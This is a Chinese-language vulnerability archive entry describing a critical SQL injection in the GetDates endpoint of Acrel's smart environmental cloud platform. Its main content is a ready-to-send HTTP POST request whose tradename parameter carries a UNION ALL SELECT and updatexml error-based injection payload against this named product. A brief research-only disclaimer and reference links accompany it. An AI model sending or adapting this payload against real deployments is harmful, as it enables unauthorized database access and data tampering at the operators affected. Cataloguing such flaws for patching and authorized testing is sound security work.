---
title: 安科瑞-智能环保云平台 /MainMonitor/GetEnterpriseInfoMapByDate/GetDates SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: ''
product: 安科瑞 智能环保云平台
published: '2025-12-05'
poc: Public
language: http
source: https://gobysec.net/updates#Acrel
biupoc_url: https://poc.biu.life/ti/rFUxN87q6DurQ1_OJprH84prHyLFLFbseE6wcU6Q01oUS806mex8_lJysVTxGaTfGRsik6dpEV__YBIgYWNz_qTQoK3nbnn7rcln5CNbs0_L_Abt_VPGzqjpxQ-MMV8bXU1Tx-fcr5LMuMSnrbiLKGzFBG_a8ByazQ
references:
- https://mrxn.net/jswz/acreldny-GetEnterpriseInfoMapByDate-GetDates-sqli.html
- https://www.gm7.org/archives/20022
- https://cn-sec.com/archives/4847936.html
- https://wiki.shikangsi.com/post/6005/
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/4
- https://zone.ci/e/tags/index.php?page=6&tagname=sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E&line=25&tempid=11
---

# 安科瑞-智能环保云平台 /MainMonitor/GetEnterpriseInfoMapByDate/GetDates SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rFUxN87q6DurQ1_OJprH84prHyLFLFbseE6wcU6Q01oUS806mex8_lJysVTxGaTfGRsik6dpEV__YBIgYWNz_qTQoK3nbnn7rcln5CNbs0_L_Abt_VPGzqjpxQ-MMV8bXU1Tx-fcr5LMuMSnrbiLKGzFBG_a8ByazQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：安科瑞 智能环保云平台
- **收录日期**：2025-12-05
- **PoC 状态**：Public

## 描述

安科瑞智能环保云平台是一款用于环境监测和管理的云平台。该漏洞存在于/MainMonitor/GetEnterpriseInfoMapByDate/GetDates接口中，攻击者可以通过构造恶意的SQL语句注入到接口参数中，进而获取数据库信息或对数据库进行未授权操作，可能导致敏感信息泄露或数据篡改。

## PoC

```http
POST /MainMonitor/GetEnterpriseInfoMapByDate/GetDates HTTPS/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

DeviceId=1&tradename=' UNION ALL SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,updatexml(1,concat(0x7e,CHAR(97,115,100,97,115,100,97,115,99,115,104),0x7e),1),NULL,NULL,NULL,NULL,NULL#
```

独立文件：[`pocs/2025/2025_安科瑞-智能环保云平台-mainmonitor-getenterpriseinfomapbydate-getdates-sql-注入漏洞.http`](../../pocs/2025/2025_安科瑞-智能环保云平台-mainmonitor-getenterpriseinfomapbydate-getdates-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Acrel
- https://mrxn.net/jswz/acreldny-GetEnterpriseInfoMapByDate-GetDates-sqli.html
- https://www.gm7.org/archives/20022
- https://cn-sec.com/archives/4847936.html
- https://wiki.shikangsi.com/post/6005/
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/4
- https://zone.ci/e/tags/index.php?page=6&tagname=sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E&line=25&tempid=11
